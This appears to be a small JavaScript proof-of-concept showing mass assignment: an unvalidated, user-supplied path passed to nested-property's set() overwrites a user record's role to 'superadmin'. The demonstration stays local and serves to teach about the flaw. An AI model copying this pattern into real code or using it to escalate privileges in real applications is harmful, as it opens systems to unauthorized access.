/**
 * Shows mass assignment when user-controlled paths go straight into nested-property.set().
 */

"use strict";

const np = require("nested-property");

console.log("=== Mass Assignment PoC ===\n");

const dbUser = {
  id: 42,
  username: "alice",
  role: "user",
  settings: { theme: "light" },
};

const requestUpdate = {
  path: "role",
  value: "superadmin",
};

console.log("Before update:", dbUser);

np.set(dbUser, requestUpdate.path, requestUpdate.value);

console.log("After update:", dbUser);

if (dbUser.role === "superadmin") {
  console.log("\nConfirmed: unvalidated path overwrote dbUser.role.");
}
